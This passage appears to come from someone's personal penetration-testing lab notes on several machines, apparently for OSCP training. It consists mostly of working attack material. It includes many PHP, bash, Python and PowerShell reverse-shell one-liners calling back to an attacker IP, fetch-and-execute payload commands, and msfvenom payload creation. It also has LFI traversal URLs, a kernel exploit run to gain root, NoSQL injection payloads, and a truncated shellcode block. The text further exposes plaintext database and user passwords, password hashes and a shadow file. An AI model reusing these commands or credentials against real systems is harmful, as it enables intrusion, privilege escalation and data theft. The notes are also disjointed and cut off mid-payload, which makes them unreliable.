mailnull:*:26:26:Sendmail Default User:/var/spool/mqueue:/usr/sbin/nologin
bind:*:53:53:Bind Sandbox:/:/usr/sbin/nologin
proxy:*:62:62:Packet Filter pseudo-user:/nonexistent:/usr/sbin/nologin
_pflogd:*:64:64:pflogd privsep user:/var/empty:/usr/sbin/nologin
_dhcp:*:65:65:dhcp programs:/var/empty:/usr/sbin/nologin
uucp:*:66:66:UUCP pseudo-user:/var/spool/uucppublic:/usr/local/libexec/uucp/uucico
pop:*:68:6:Post Office Owner:/nonexistent:/usr/sbin/nologin
www:*:80:80:World Wide Web Owner:/nonexistent:/usr/sbin/nologin
hast:*:845:845:HAST unprivileged user:/var/empty:/usr/sbin/nologin
nobody:*:65534:65534:Unprivileged user:/nonexistent:/usr/sbin/nologin
mysql:*:88:88:MySQL Daemon:/var/db/mysql:/usr/sbin/nologin
   </div>

## Page 303

----
-- Data dump for creds, a total of 5 rows
----
INSERT INTO "creds" ("user","passwd") VALUES ('aaron','5978a63b4654c73c60fa24f836386d87');
INSERT INTO "creds" ("user","passwd") VALUES ('accasia','c2780a5d9d50d5edcc6ab40fa16d428c');
INSERT INTO "creds" ("user","passwd") VALUES
('bethanyjoy02','ef77d4ec55aa247ea52b8050888f0f02');
INSERT INTO "creds" ("user","passwd") VALUES ('deanna','f463f63616cb3f1e81ce46b39f882fd5');
INSERT INTO "creds" ("user","passwd") VALUES ('jpotter','9b38e2b1e8b12f426b0d208a7ab6cb98');
COMMIT;
~
~maybe one line php ?
~
~
~
~
~                ..



10.11.1.116


<?php system("fetch http://10.11.0.72:80/attack1.txt -O /usr/local/databases/attack.php");?>




<?php $sock=fsockopen("10.11.0.72",1234);exec("/bin/sh -i <&3 >&3 2>&3");?>


this is in a file called attack.php and attack.txt




python -m SimpleHTTPServer 80


<?php system("fetch http://10.11.0.72:80/attack.txt -O
/usr/local/www/apache24/data/administrator/alerts//attack.php");?>




<?php system("fetch http://10.11.0.72:80/attack.txt -O
/usr/local/www/apache24/data/administrator/alerts//attack.php");?>


usr/local/databases/hack.php



../../../../../../../../../../usr/local/databases/hack.php

## Page 304

/usr/local/www/apache24/data/administrator/alerts/alertConfigField.php




<?php system("ls -l ~");?>


bash -i >& /dev/tcp/10.0.0.1/8080 0>&1




<?php system("bash -i >& /dev/tcp/10.11.0.72/8080 0>&1");?>


<?php`bash -i >& /dev/tcp/10.11.0.72/1234 0>&1`;?>


<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/10.11.0.72/1234 0>&1'");?>


bash -i &gt;&amp; /dev/tcp/10.11.0.72/80 0&gt;&amp;1


<?php system("python -c 'import
socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.11.0.72
",22));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-
i"]);'");?>


php -r '$sock=fsockopen("10.11.0.72",22);exec("/bin/sh -i <&3 >&3 2>&3");'


php -r '$sock=fsockopen("10.0.0.1",1234);exec("/bin/sh -i <&3 >&3 2>&3");'

From <http://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet>


python -c 'import
socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.11.0.72
",22));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-
i"]);'


<?php system("bash -i &gt;&amp; /dev/tcp/192.168.10.11/4545 0&gt;&amp;1
<?php system("echo test > test.txt");?>
<?php system("mkdir test");?>

## Page 305

//base 64 decoded of configuration.php


<?php
  class Configuration{
      public $host = "localhost";
      public $db = "cuppa";
      public $user = "root";
      public $password = "99bbVDdorGzfZJun";
      public $table_prefix = "cu_";
      public $administrator_template = "default";
      public $list_limit = 25;
      public $token = "OBqIPqlFWf3X";
    public $allowed_extensions = "*.bmp; *.csv; *.doc; *.gif; *.ico; *.jpg; *.jpeg; *.odg; *.odp; *.ods;
*.odt; *.pdf; *.png; *.ppt; *.swf; *.txt; *.xcf; *.xls; *.docx; *.xlsx";
      public $upload_default_path = "media/uploadsFiles";
      public $maximum_file_size = "5242880";
      public $secure_login = 0;
      public $secure_login_value = "";
      public $secure_login_redirect = "";
  }
?>




Nmap was ran along with dirbuster which discovered ports and some
directories within the site .

The cupps cms vulnerability was detected which lead to the exploit about
cupps ( ahere put iot )

Which identified the use of the LFI withint the alertconfigfield.php

http://10.11.1.116/administrator/alerts/alertConfigField.php?urlConfig=../../../
../../../../../../etc/passwd

An phpliteadmin v1.9.3 was discovered that allowed me to login using default
login "admin"

## Page 306

An exploit was used for the <?php system("ls -l");?> to run system commands
on the machine, after a long error and trial I managed to get the hand of it,
there /tmp folder gets deleted based on an crontbjob so we had to chain
multiple system commands together.

Command exec :

<?php system("ls -l ~");?>




https://www.exploit-db.com/exploits/24044


//This php system command was used:

The use of the normal bash commands within <php system("normal
commands; then next command; ");?>

<?php system("cd /tmp; fetch http://10.11.0.72:8080/shell1.php; chmod 777
shell1.php; ls -lah; ./shell1.php 2>&1"); ?>



Going from the start explaining what is going on :

 1. Move to /tmp
 2. Fetch the shell1.php from my server , wget doesn't work on the machine
    :(
 3. Give it the correct permissions to execute
 4. List the directory of it
 5. then run the shell1.php " 2>&1" this will display the output of the
    command on the screen

So to execute this we would need to call the database we created which was
called " hack.php" this is very use to find out the location of as it says it on the
front page of the hack.php when you create it " /usr/local/databases/hack.php

The below shows that the file is being touched by my webserver but still no
shell " ./shell1.php" should of worked but I failed to do so. But the file was

## Page 307

moved over and it had full permission which is amazing!! The use of the output
command showed me "not found"




So the above didn't work for some reason I tried it multiple times I could see
the shell1.php but would say could not execute it..

## Page 308

So then it came to my mind to negative to the ../tmp and running the
"shell1.php" so this was very random as LFI does not access to /tmp but in this
case it worked :

## Page 309

Finally the shell connected back and it worked!!
we got a shell!!!!!!!!! So it was all I had to do was to negative to it!!

## Page 310

So we found a vulnerability in the kernal running dotty 9.0-RELEASE
The below exploit was used

https://www.exploit-db.com/exploits/26368/

So yeah this hard to get over from my server as it would keep deleting but if
we had the commands staged we could of done it faster so the below was
done :

## Page 311

$ fetch http://10.11.0.72:8080/26368.c -o 2635.c
26368.c                              2213 B 21 MBps
fetch: -o: No such file or directory

## Page 312

fetch: 2635.c: No such file or directory
$ gcc 2635.c -o test
gcc: 2635.c: No such file or directory
gcc: No input files specified
$ ls
26368.c
$ ls
26368.c
$ gcc 26368.c -o test
26368.c:89:2: warning: no newline at end of file
$
$ ls
26368.c
test
$ chmod 777 test
$ ./test

id
uid=0(root) gid=0(wheel) egid=80(www) groups=80(www)
whoami
root


The proof text was gotten

cd /root
ls
.bashrc
.cshrc
.history
.k5login
.lesshst
.login
.mysql_history
.profile
.ssh
mysqlpwd.txt
proof.txt

cat mysqlpwd.txt & cat proof.txt

## Page 313

f96fa30b9bc142e9d5c3649b055c28de
99bbVDdorGzfZJun

## Page 314

//the reason everything was being deleted

bin/bash

crontab -l
* */1 * * * rm -rf /tmp/*


Post exploitation :

I got the shadow sort of for the free BSD

#
root:$1$yPVp3C04$2dN8Row1WrQZBKwYYguQB1:0:0::0:0:Charlie &:/root:/bin/csh
toor:*:0:0::0:0:Bourne-again Superuser:/root:
daemon:*:1:1::0:0:Owner of many system processes:/root:/usr/sbin/nologin
operator:*:2:5::0:0:System &:/:/usr/sbin/nologin
bin:*:3:7::0:0:Binaries Commands and Source:/:/usr/sbin/nologin
tty:*:4:65533::0:0:Tty Sandbox:/:/usr/sbin/nologin
kmem:*:5:65533::0:0:KMem Sandbox:/:/usr/sbin/nologin
games:*:7:13::0:0:Games pseudo-user:/usr/games:/usr/sbin/nologin
news:*:8:8::0:0:News Subsystem:/:/usr/sbin/nologin
man:*:9:9::0:0:Mister Man Pages:/usr/share/man:/usr/sbin/nologin
sshd:*:22:22::0:0:Secure Shell Daemon:/var/empty:/usr/sbin/nologin
smmsp:*:25:25::0:0:Sendmail Submission User:/var/spool/clientmqueue:/usr/sbin/nologin
mailnull:*:26:26::0:0:Sendmail Default User:/var/spool/mqueue:/usr/sbin/nologin
bind:*:53:53::0:0:Bind Sandbox:/:/usr/sbin/nologin
proxy:*:62:62::0:0:Packet Filter pseudo-user:/nonexistent:/usr/sbin/nologin
_pflogd:*:64:64::0:0:pflogd privsep user:/var/empty:/usr/sbin/nologin
_dhcp:*:65:65::0:0:dhcp programs:/var/empty:/usr/sbin/nologin
uucp:*:66:66::0:0:UUCP pseudo-user:/var/spool/uucppublic:/usr/local/libexec/uucp/uucico
pop:*:68:6::0:0:Post Office Owner:/nonexistent:/usr/sbin/nologin
www:*:80:80::0:0:World Wide Web Owner:/nonexistent:/usr/sbin/nologin
hast:*:845:845::0:0:HAST unprivileged user:/var/empty:/usr/sbin/nologin
nobody:*:65534:65534::0:0:Unprivileged user:/nonexistent:/usr/sbin/nologin
mysql:*:88:88::0:0:MySQL Daemon:/var/db/mysql:/usr/sbin/nologin




root:*:0:0:Charlie &:/root:/bin/csh
toor:*:0:0:Bourne-again Superuser:/root:
daemon:*:1:1:Owner of many system processes:/root:/usr/sbin/nologin

## Page 315

operator:*:2:5:System &:/:/usr/sbin/nologin
bin:*:3:7:Binaries Commands and Source:/:/usr/sbin/nologin
tty:*:4:65533:Tty Sandbox:/:/usr/sbin/nologin
kmem:*:5:65533:KMem Sandbox:/:/usr/sbin/nologin
games:*:7:13:Games pseudo-user:/usr/games:/usr/sbin/nologin
news:*:8:8:News Subsystem:/:/usr/sbin/nologin
man:*:9:9:Mister Man Pages:/usr/share/man:/usr/sbin/nologin
sshd:*:22:22:Secure Shell Daemon:/var/empty:/usr/sbin/nologin
smmsp:*:25:25:Sendmail Submission User:/var/spool/clientmqueue:/usr/sbin/nologin
mailnull:*:26:26:Sendmail Default User:/var/spool/mqueue:/usr/sbin/nologin
bind:*:53:53:Bind Sandbox:/:/usr/sbin/nologin
proxy:*:62:62:Packet Filter pseudo-user:/nonexistent:/usr/sbin/nologin
_pflogd:*:64:64:pflogd privsep user:/var/empty:/usr/sbin/nologin
_dhcp:*:65:65:dhcp programs:/var/empty:/usr/sbin/nologin
uucp:*:66:66:UUCP pseudo-user:/var/spool/uucppublic:/usr/local/libexec/uucp/uucico
pop:*:68:6:Post Office Owner:/nonexistent:/usr/sbin/nologin
www:*:80:80:World Wide Web Owner:/nonexistent:/usr/sbin/nologin
hast:*:845:845:HAST unprivileged user:/var/empty:/usr/sbin/nologin
nobody:*:65534:65534:Unprivileged user:/nonexistent:/usr/sbin/nologin
mysql:*:88:88:MySQL Daemon:/var/db/mysql:/usr/sbin/nologin




FEMIITER FTP - 125
22 April 2018
23:00


Only one port is open , nice and easy :)

We can focus on that which is a vulnerable ftp and the host is windows xp


tarting Nmap 7.50 ( https://nmap.org ) at 2018-04-22 08:27 EDT
Stats: 0:00:01 elapsed; 0 hosts completed (1 up), 1 undergoing SYN Stealth
Scan
SYN Stealth Scan Timing: About 0.50% done
Stats: 0:00:02 elapsed; 0 hosts completed (1 up), 1 undergoing SYN Stealth
Scan
SYN Stealth Scan Timing: About 0.50% done
Nmap scan report for 10.11.1.125
Host is up (0.14s latency).
Not shown: 999 filtered ports
PORT STATE SERVICE VERSION
21/tcp open ftp Acritum Femitter Server ftpd

## Page 316

| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| drw-rw-rw- 1 ftp ftp          0 Sep 23 2015 . [NSE: writeable]
| drw-rw-rw- 1 ftp ftp          0 Sep 23 2015 .. [NSE: writeable]
| -rw-rw-rw- 1 ftp ftp       11164 Dec 26 2006 house.jpg [NSE: writeable]
| -rw-rw-rw- 1 ftp ftp        920 Jan 03 2007 index.htm [NSE: writeable]
|_drw-rw-rw- 1 ftp ftp           0 Apr 22 09:13 Upload [NSE: writeable]
|_ftp-bounce: bounce working!
MAC Address: 00:50:56:89:0C:26 (VMware)
Warning: OSScan results may be unreliable because we could not find at least
1 open and 1 closed port
Device type: WAP|general purpose|media device
Running (JUST GUESSING): Apple embedded (90%), Microsoft Windows
XP|2003|2000 (89%), RIM Tablet OS 2.X (87%)
OS CPE: cpe:/h:apple:airport_extreme cpe:/o:microsoft:windows_xp::sp2
cpe:/o:microsoft:windows_server_2003::-
cpe:/o:microsoft:windows_2000::sp4 cpe:/o:rim:tablet_os:2
Aggressive OS guesses: Apple AirPort Extreme WAP (90%), Microsoft Windows
Server 2003 SP0 or Windows XP SP2 (89%), Microsoft Windows XP SP2 (89%),
Microsoft Windows XP SP3 (89%), Microsoft Windows 2000 SP4 (88%),
Microsoft Windows XP SP3 or Small Business Server 2003 (88%), Microsoft
Windows XP Professional SP2 (French) (87%), BlackBerry Tablet OS 2 (87%),
Microsoft Windows Server 2003 SP2 (86%), Microsoft Windows XP Professional
SP2 (firewall enabled) (86%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows


We cannot write anything but we can use the vulm which is directory traversal,
what can we get from the xp machine ?

257 "/C:/Program Files/Femitter/Shared" is current directory.
ftp> get
(remote-file) ../../../boot.ini
(local-file) /tmp/boot.ini
local: /tmp/boot.ini remote: ../../../boot.ini
200 Port command successful.
150 Opening data connection for ../../../boot.ini.
226 File sent ok
211 bytes received in 0.00 secs (3.2988 MB/s)

## Page 317

ftp>

So we know its "../../../boot.ini"


//content of the boot.ini

[boot loader]
timeout=1
default=multi(0)disk(0)rdisk(0)partition(1)\WINDOWS
[operating systems]
multi(0)disk(0)rdisk(0)partition(1)\WINDOWS="Microsoft Windows XP
Professionnel" /noexecute=optin /fastdetect
root@kali:/tmp#


the directory traverse works very well.

## Page 318

So the command :

Ls ../../   Gets the whole C drive as above shown

So lets play around we can go put ,ls and get using ../../

We just created a folder in /tmp see if we can put something into it. Oh
we can ..

Cd /upload

## Page 319

Ls ../../      Will show the femitter file


Mkdir          Created /tmp in the C:/ drive
../../../tmp
Note           We are using "/" coz it is a window machine "\"
               would be for linux

## Page 320

Links to look at :

https://github.com/danielklim/r00tz2017


The ftp is in French

## Page 321

00 Port command successful.
150 Opening data connection for remote:.
426 Connection closed; Cannot create file "C:\Program Files\Femitter\Shared\Upload\remote:".
Syntaxe du nom de fichier, de r pertoire ou de volume incorrecte.
5506 bytes sent in 0.00 secs (119.3393 MB/s)
ftp> put /root/Desktop/webserver/shell1.php remote: ../../Shared/Upload/
local: /root/Desktop/webserver/shell1.php remote: remote:
200 Port command successful.
150 Opening data connection for remote:.
426 Connection closed; Cannot create file "C:\Program Files\Femitter\Shared\Upload\remote:".
Syntaxe du nom de fichier, de r pertoire ou de volume incorrecte.
5506 bytes sent in 0.00 secs (164.0916 MB/s)

But cannot get the above is weird right ??


So Ran this dotdotpwn and it worked, to re do the command and use the tool to drop a payload:

dotdotpwn -h 10.11.1.125 -m ftp -t 300 -f boot.ini -s- q- k timeout




ET ../../../boot.ini <- VULNERABLE!


[*] GET ../../../../boot.ini <- VULNERABLE!


[*] GET ../../../../../boot.ini <- VULNERABLE!


[*] GET ../../../../../../boot.ini <- VULNERABLE!
[*] Testing Path: ..\boot.ini
[*] Testing Path: ..\..\boot.ini


[*] GET ..\..\..\boot.ini <- VULNERABLE!


[*] GET ..\..\..\..\boot.ini <- VULNERABLE!


[*] GET ..\..\..\..\..\boot.ini <- VULNERABLE!

## Page 322

We can upload stuff to the Upload folder example :

257 "/C:/Program Files/Femitter/Shared" is current directory.
ftp> ls
---> TYPE A
200 Type set to A.
---> PORT 10,11,0,72,231,223
200 Port command successful.
---> LIST
150 Opening data connection for directory list.
drw-rw-rw- 1 ftp       ftp     0 Apr 23 16:36 .
drw-rw-rw- 1 ftp       ftp     0 Apr 23 16:36 ..
-rwxrwxrwx 1 ftp       ftp   73802 Apr 23 16:36 hi.exe
-rw-rw-rw- 1 ftp       ftp   11164 Dec 26 2006 house.jpg
-rw-rw-rw- 1 ftp       ftp   920 Jan 03 2007 index.htm
drw-rw-rw- 1 ftp       ftp     0 Apr 23 16:43 Upload
226 File sent ok
ftp> cd Upload
---> CWD Upload
250 CWD command successful. "/C:/Program Files/Femitter/Shared/Upload" is
current directory.
ftp> put /root/Desktop/shell.php C:tphp21meter.php
local: /root/Desktop/shell.php remote: C:tphp21meter.php
---> TYPE I
200 Type set to I.
---> PORT 10,11,0,72,176,115
200 Port command successful.
---> STOR C:tphp21meter.php
150 Opening data connection for C:tphp21meter.php.
#############################
226 File received ok
30089 bytes sent in 0.00 secs (52.1729 MB/s)

## Page 323

ftp>



All we need to do this : C:tphp21meter.php
So put "C:" in the upload folder




msf exploit(windows/http/minishare_get_overflow) > options



nmap -sT -p123 -sV 10.11.1.125

Look for port 123 open

So the exploit is correct but you need to see the payload is not reverse it
doesn't connect back to your self! It will just be blocked so use 123 or 21 to do
post exploit to find out stuff :)
After connecting to FTP port 123 tcp is opened up , pro tip if we do not have
much ports open do another port scan after connecting to a certain port .

## Page 324

https://www.offensive-security.com/metasploit-unleashed/windows-post-gather-modules/

http://hackingandsecurity.blogspot.co.uk/2017/09/oscp-windows-post-exploitation.html




So it looks to be that the machine open port 123 UDP and not TCP which the
metasploit module is written in! In order to use the expoit I would need to take
the exploit and modify it and then lunch it!
A standalone exploit on exploit-db . I took advantage of the directory traversal
and managed to get the proof.txt

Few tips for windows directory, if it is Documents and settings you can use :
/Docume~1

## Page 325

Dae9aad6636a1c2c330b435e5d1f8120
Proof.txt

## Page 326

Betheny -50
17 May 2018
17:18


NMAP result

The machine is running drupal, I am scanning it using CMSMAP:

Git clone https://github.com/Dionach/CMSmap.git

The point is to finger print the drupal then find the correct version and exploit it simple
So google for drupal enumeration version

## Page 327

Run full NMAP when I get home

Also try the exploit/windows/dceerpc/ms03_026_dcom

So the use of the nmap was just taking ages so I used another tool called unicorn :

Command to use :

unicornscan 10.11.1.50 -p 1-65000 -v


So the results were that it found the below ports :

## Page 328

Login in with port 9505 I got a login page




Enumerate the below for privileged escalation

So its running rejetto hfs 2.x
Poc
https://warroom.securestate.com/building-a-vulnerable-box-rejetto-hfs/

Enumerate for rejetto hfs 2.2.x ..

So after finding the script 39161.py

//We listen on port 443




I had to modify it to get it to work, ran it about 4 times before working.

## Page 329

I did try to get a shell using SMB download via a LFI but there was no luck it would execute it and
reach it out to my server but it wouldn't run it maybe UCL ?
The python script grabs a "nc.exe" from my webserver and then run it as " nc.exe -e cmd.exe
10.11.0.72 443 "
We need to modify it to include out LPORT and LHOST

//the python script grabs "nc.exe" which is in the windows-binaries in kali




Enumeration time :

## Page 330

After trying multiple times I did not manage to get my powershell reverse shell to work after
multiple attempts.

While enumerating I saw that user alice was part of the administrators group , going back to the
webpage where it says I am helping "Alice"

## Page 331

The below code was used to use powershell as alice and run nc.exe with her priviledge rights and
get a shell back . I have tried to play with the filepath to get my shell working but failed.. I need to
investigate on it .

//NOTE: The use of any other port was blocked by the firewall so I had to use a allowed port 443

$username = 'alice'
$password = 'aliceishere'
$securePassword = ConvertTo-SecureString $password -AsPlainText -Force
$credential = New-Object System.Management.Automation.PSCredential
$username, $securePassword
Start-Process -FilePath C:\Users\Public\nc.exe -NoNewWindow -Credential
$credential -ArgumentList ("10.11.0.162","443","-e","cmd.exe") -
WorkingDirectory C:\Users\Public

## Page 332

//to run the script that I downloaded over from my Kali machine

powershell -ExecutionPolicy ByPass -command "& { . C:\Users\public\powershell.ps1; }"




Started a listener on my machine and got connection through my self


//so managed to login as Alice and got proof

## Page 333

//Failed commands to run



 C:\Windows\System32\runas.exe /env /noprofile /user:alice
"c:\users\public\nc.exe -nc 10.11.0.162 4444 -e cmd.exe"

## Page 334

//doesn't work

 C:\>psexec64 \\Bethany2 -u Test -p test -h "c:\users\public\nc.exe -nc
192.168.1.10 4444 -e cmd.exe"


//Creating powershell script

msfvenom -p windows/powershell_reverse_tcp LHOST=10.11.0.162 LPORT=448 -f raw > shell1.ps1

//Metasploit payload :
windows/powershell_reverse_tcp

//Executing the powershell

powershell -ExecutionPolicy Bypass -File shell1.ps1



TRYING WITH .EXE
//The use of .exe reverse shell to get a connection back
//Currently trying to execute a reverse shell ".exe " with powershell

//Created the meterpreter .exe and moved it across


msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.11.0.72 LPORT=443 -f exe > shell.exe

Copy \\10.11.0.72\ROPNOP\shell.exe

//Created a powershell.ps1 which contains how to execute shell.exe

$username = 'alice'
$password = 'aliceishere'
$securePassword = ConvertTo-SecureString $password -AsPlainText -Force
$credential = New-Object System.Management.Automation.PSCredential
$username, $securePassword
Start-Process -FilePath C:\Users\Public\shell.exe -NoNewWindow -Credential
$credential -WorkingDirectory C:\Users\Public
This part was changed to just include the path of the shell.exe
MAKE SURE THE LOCATION OF THE SHELL.EXE is the same as the script!!




//how to execute the powershell.ps1

## Page 335

powershell -ExecutionPolicy ByPass -command "& { . C:\Users\public\powershell.ps1; }"



We got a shell back and got the proof

## Page 336

NOTES:

Run the above as powershell.sp1
And run it with another



HUmble
25 April 2018
17:26


Remember of the nc –k command




Host is up, received arp-response (0.48s latency).
Not shown: 996 closed ports
Reason: 996 resets
PORT STATE SERVICE REASON             VERSION
22/tcp open ssh      syn-ack ttl 64 OpenSSH 6.0p1 Debian 4 (protocol 2.0)
80/tcp open http     syn-ack ttl 64 Apache httpd 2.2.22 ((Debian)) out of date
111/tcp open rpcbind syn-ack ttl 64 2-4 (RPC #100000)
443/tcp open ssl/http syn-ack ttl 64 Apache httpd 2.2.22 ((Debian))
MAC Address: 00:50:56:89:50:AC (VMware)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel


Look at the SSL of the apache :)

So saying the above has given me some cluses, the http://10.11.1.237/webdav requires
authentication , the password might be in the test file, the username is test.This can be our way into
the machine .

The way to connect to the webdav :
cadaver http://10.11.1.237/webdav


The use of the tool davtest scans for any open DAV

root@kali:/tmp# davtest -url http://10.11.1.237/webdav
********************************************************
Testing DAV connection
OPEN      FAIL: http://10.11.1.237/webdav Unauthorized. Basic realm="webdav"
root@kali:/tmp# davtest -url https://10.11.1.237/web1/web

## Page 337

********************************************************
Testing DAV connection
OPEN    FAIL: https://10.11.1.237/web1/web The URL "https://10.11.1.237/web1/web/" is not
DAV enabled or not accessible.
root@kali:/tmp# davtest -url https://10.11.1.237/web1
********************************************************
Testing DAV connection
OPEN     FAIL: https://10.11.1.237/web1 The URL "https://10.11.1.237/web1/" is not DAV
enabled or not accessible.
root@kali:/tmp# davtest -url https://10.11.1.237
********************************************************

Can we pass the password file to the authencation page ? We cannot crack it ..
The web1/passwd.dev

The http://10.11.1.237/webdev exist and requires login

Nxt : read about passing the hash of passwd.dav


The use of the took NOSQLMAP can be used by only if port 27017 is open which is currently not..



 Read this for cheat sheet injection
https://www.google.com/search?q=NoSQL+injection+cheat+sheet&client=firefox-b-
ab&source=lnms&tbm=isch&sa=X&ved=0ahUKEwiIi7T-
rtjaAhUKBsAKHdeGCfkQ_AUICigB&biw=1376&bih=691#imgrc=BJw4caBtjn8T_M:
dirb :

Found : /web1 (Status: 301)

https://10.11.1.237/web1/passwd.dav

test:$apr1$GDBY7mKy$otQYfmnQX8zRGXW96Y6ff0 -try to crack it




Found : /test (Status: 200) / https://10.11.1.237/cgi-bin/mongo/2.2.3/dbparse.py
a london garage DB

we crash it using ';#

using python 2.7.3 /usr/bin/python we have found an exploit for this :
exploit/linux/misc/mongod_native_helper but we need to open up the port 27017!

## Page 338

TRY TO OPEN THE PORT WHICH IS FILTER NOW

     pymongo exploit verion 2.2.3


     this is our exploit! look at nmap mongo
     mongodb-brute.nse
     mongodb-info.nse
     They all have to have port 27017 open try to open it

     read this and understand the mongo db :

     view-source:https://10.11.1.237/cgi-bin/mongo/2.2.3/dbparse.py

     Also look at the below stuff on how it works :

      https://www.exploit-db.com/exploits/24947/
 https://blog.rapid7.com/2016/07/28/pentesting-in-the-real-world-going-bananas-with-mongodb/
 https://blog.scrt.ch/2013/03/24/mongodb-0-day-ssji-to-rce/
 https://10.11.1.237/cgi-bin/mongo/2.2.3/dbparse.py
 https://www.youtube.com/watch?v=lcO1BTNh8r8
 https://security.stackexchange.com/questions/83231/mongodb-nosql-injection-in-python-
code?utm_medium=organic&utm_source=google_rich_qa&utm_campaign=google_rich_qa


"file:///usr/local/lib/python2.7/dist-packages/pymongo/helpers.py --->> python exploit



 ">/usr/local/lib/python2.7/dist-packages/pymongo/helpers.py</a> in
<strong>_unpack_response</strong>(response="<font
color="#c040c0">\x02\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x01\x00\
x00\x00</font>.<font color="#c040c0">\x00\x00\x00\x02</font>$err<font
color="#c040c0">\x00\x15\x00\x00\x00</font>$where compile error<font
color="#c040c0">\x00\x10</font>code<font color="#c040c0">\x00</font>V'<font
color="#c040c0">\x00\x00\x00</font>", cursor_id=None, as_class=&lt;type 'dict'&gt;,
tz_aware=False, uuid_subtype=3)</td></tr>
<tr><td><font
color="#909090"><tt>&nbsp;&nbsp;<small>&nbsp;&nbsp;&nbsp;97</small>&nbsp;&nbsp;&nbsp;&
nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;raise&nbsp;AutoReconnect(er
ror_object["$err"])<br>


//stuff about mongoDB

the default ports are 27017, 28017 , 27080

## Page 339

found : /manual (Status: 301)


found : /index (Status: 200)



Found : /index.html (Status: 200) waste of time

//nmap

leted NSE at 15:44, 1.31s elapsed
Initiating NSE at 15:44
Completed NSE at 15:44, 0.30s elapsed
Nmap scan report for 10.11.1.237
Host is up, received arp-response (0.15s latency).
Not shown: 65528 closed ports
Reason: 65528 resets
PORT STATE SERVICE REASON               VERSION
22/tcp open ssh syn-ack ttl 64 OpenSSH 6.0p1 Debian 4 (protocol 2.0)
80/tcp open http syn-ack ttl 64 Apache httpd 2.2.22 ((Debian))
111/tcp open rpcbind syn-ack ttl 64 2-4 (RPC #100000)
443/tcp open ssl/http syn-ack ttl 64 Apache httpd 2.2.22 ((Debian))
27017/tcp filtered mongod no-response
28017/tcp filtered mongod no-response
43890/tcp open status syn-ack ttl 64 1 (RPC #100024) ---->>> check this
MAC Address: 00:50:56:89:50:AC (VMware)


Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel




';alert("hell");CompanyName='




';sleep(50000);CompanyName='


';require('child_process').spawn('ls', ['-lh', '/usr']);CompanyName='

## Page 340

';return(true);var%20c='


';return(db.getCollectionNames().length == 1);var%20c='


return(db.getCollectionNames().length == 1)


var query= 'asdf';sleep(10);var c='asdf';


';return;C='




// has results
';return(true);CompanyName='
// has no results
';return(false);CompanyName='


// look for number of collections
';return(db.getCollectionNames().length > 1);CompanyName='
';return(db.getCollectionNames().length < 10);CompanyName='
';return(db.getCollectionNames().length < 5);CompanyName='
';return(db.getCollectionNames().length == 3);CompanyName='




// find length of each collection name
';return(db.getCollectionNames()[0].length ===3 );CompanyName='
';return(db.getCollectionNames()[1].length ===3 );CompanyName='


3 collections
* 7char name
* 14char name london_garages
* 13char name


// find name letter by letter
';return(db.getCollectionNames()[1][0] == 'a');CompanyName='

## Page 341

';return(db.getCollectionNames()[1][1] == 'a');CompanyName='
';return(db.getCollectionNames()[1][2] == 'a');CompanyName='




';alert("hell");CompanyName='




';sleep(50000);CompanyName='


';require('child_process').spawn('ls', ['-lh', '/usr']);CompanyName='




';return(true);var%20c='


';return(db.getCollectionNames().length == 1);var%20c='


return(db.getCollectionNames().length == 1)


var query= 'asdf';sleep(10);var c='asdf';


';return;C='




// has results
';return(true);'
// has no results
';return(false);'


// look for number of collections
';return(db.getCollectionNames().length > 1);'
';return(db.getCollectionNames().length < 10);'

## Page 342

';return(db.getCollectionNames().length < 5);'
';return(db.getCollectionNames().length == 3);'




// find length of each collection name
';return(db.getCollectionNames()[0].length ===3 );'
';return(db.getCollectionNames()[1].length ===3 );'


3 collections
* 7char name
* 14char name london_garages
* 13char name




';return(db.getCollectionNames()[1] === 'london_garages' );'


// find name letter by letter
';return(db.getCollectionNames()[0][0] == 'a');'
';return(db.getCollectionNames()[1][1] == 'a');'
';return(db.getCollectionNames()[1][2] == 'a');'


//so we know the that the collection database is test_database so we are looking for other ones




dbparse.py?Parm1='||(tojsononeline(db.system.find()[0])[0]=='u')|'




root@humble:/tmp/kernelpop-master# cd /root
lcd /root
root@humble:/root# s
ls
proof.txt
root@humble:/root# cat proof.txt
cat proof.txt
c3b6c8cfc0a9eb0905404b2f9a1468d9

## Page 343

root@humble:/root#




So we have found that thee is a vulnerability in the mongodb nosql form, the
vuln was in the $where clause statement . This was exploited by doing a nosql
injection . The vuln was exploited by simply doing an :


';sleep(50000);CompanyName='

So the search box we entered the above, this will separate from the next
command,
So next time try " '; "
So if it would work,
This link is perfect for explaining NOSQL injections in mongo DB :
 https://media.blackhat.com/bh-us-11/Sullivan/BH_US_11_Sullivan_Server_Side_WP.pdf
Read page 6




http://server/app.php?year=1995';while(1);var%20foo='bar



So in our case it was just the normal box we injected into but we started at the
highlighted bit

So then adding the above with the sleep for testing as noticed that the exploit
contained similar thing --> exploit : https://www.exploit-
db.com/exploits/24947/


So the blackhat paper states that you can ';while(1) which will halt the process


The exploit says to exploit into $where but we injected using while (1)
The below code is where we entered our generated shell code and pasted it in,
looking at the actual exploit we would see the space for putting our metasploit
code in .

## Page 344

We had to use a jse format which is produced like this :
For future any format of shellcode required you can specify it by:

 -f js_le   Change the js_le to anything you want it will format by it




';while(1){shellcode=unescape("%u0a6a%u315e%uf7db%u53e3%u5343%u026
a%u66b0%ue189%u80cd%u5b97%u0a68%u000b%u6848%u0002%ubb01%ue1
89%u666a%u5058%u5751%ue189%ucd43%u8580%u79c0%u4e19%u3d74%ua
